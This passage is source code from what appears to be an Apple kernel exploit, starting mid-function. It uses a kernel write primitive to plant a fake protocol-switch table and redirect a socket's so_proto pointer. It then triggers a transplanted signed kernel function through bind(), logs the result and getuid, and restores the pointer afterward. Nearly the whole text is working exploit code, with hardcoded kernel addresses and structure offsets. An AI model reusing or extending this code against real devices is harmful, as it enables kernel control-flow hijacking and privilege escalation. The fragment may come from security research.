              // Patch fake protosw: pr_usrreqs ptr at +0x48 -> fakePru, and +0x60 -> 0 (skip optional handler in sobind)
              if (wok) wok = (krw_kwrite64(fakeSop + 0x48, fakePru) == KRWStatusOK);
              if (wok) wok = (krw_kwrite64(fakeSop + 0x60, 0) == KRWStatusOK);
              // Transplant clean 0xbcad target 0xfffffff009fc00b0 (bti c; mov w0, #0xc02d; ret) from its original slot
              uint64_t testEntrySlotRt = 0xfffffff0080c9078ULL + kslide;
              uint64_t signedEntry = TXMP1Read64(testEntrySlotRt);
              TXMP1_LOG(@"STAGE_B signedEntry from slotRt=%#llx raw=%#llx wok=%d", testEntrySlotRt, signedEntry, wok ? 1 : 0);
              if (wok) wok = (krw_kwrite64(fakePru + 0x20, signedEntry) == KRWStatusOK);
              if (wok) wok = (krw_kwrite64(sock_so + 0x20, fakeSop) == KRWStatusOK);
              uint64_t rb = TXMP1Read64(sock_so + 0x20);
              TXMP1_LOG(@"STAGE_B so_proto patched rb=%#llx match=%d wok=%d", rb, rb == fakeSop ? 1 : 0, wok ? 1 : 0);

              if (wok && rb == fakeSop) {
                  struct sockaddr_in sa;
                  memset(&sa, 0, sizeof(sa));
                  sa.sin_len = 16;
                  sa.sin_family = AF_INET;
                  sa.sin_port = 0;
                  sa.sin_addr.s_addr = 0;
                  errno = 0;
                  int br = bind(fdSock, (struct sockaddr*)&sa, 16);
                  int be = errno;
                  uint32_t uidAfter = getuid();
                  TXMP1_LOG(@"STAGE_B RESULT bind ret=%d errno=%d (0x%x) expected_errno=49197 (0xc02d) MATCH=%d getuid=%d",
                            br, be, be, (br == -1 && be == 0xc02d) ? 1 : 0, uidAfter);
                  if (gTraceFd >= 0) { fsync(gTraceFd); }
              }

              // ALWAYS attempt restore before any close/deinit
              int rw1 = krw_kwrite64(sock_so + 0x20, origSopRaw);
              uint64_t rbOrig = TXMP1Read64(sock_so + 0x20);
              TXMP1_LOG(@"STAGE_B restore rc=%d rbOrig=%#llx expected=%#llx restored=%d",
                        rw1, rbOrig, origSopRaw, rbOrig == origSopRaw ? 1 : 0);
              if (rbOrig != origSopRaw) {
                  stageBOkToDeinit = NO;
                  TXMP1_LOG(@"STAGE_B RESTORE FAILED - parking forever without deinit to avoid kernel use of fake protosw");
                  if (gTraceFd >= 0) close(gTraceFd);
                  for (;;) sleep(3600);
              }
          } else {
              TXMP1_LOG(@"STAGE_B skipped precheck (not touching kernel pointers)");
          }
      } else {
          TXMP1_LOG(@"STAGE_B skipped: missing sock_so/sop/fdSock/pageAlias");
      }

      if (krw_duo_worker_io_quarantined()) {
          TXMP1_LOG(@"worker IO quarantined - parking without deinit");
          if (gTraceFd >= 0) close(gTraceFd);
          for (;;) sleep(3600);
      }
      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d v1z20 complete stageBOk=%d", ds, stageBOkToDeinit ? 1 : 0);
      if (gTraceFd >= 0) { close(gTraceFd); gTraceFd = -1; }
      finish(ds == KRWStatusOK);
    });
}
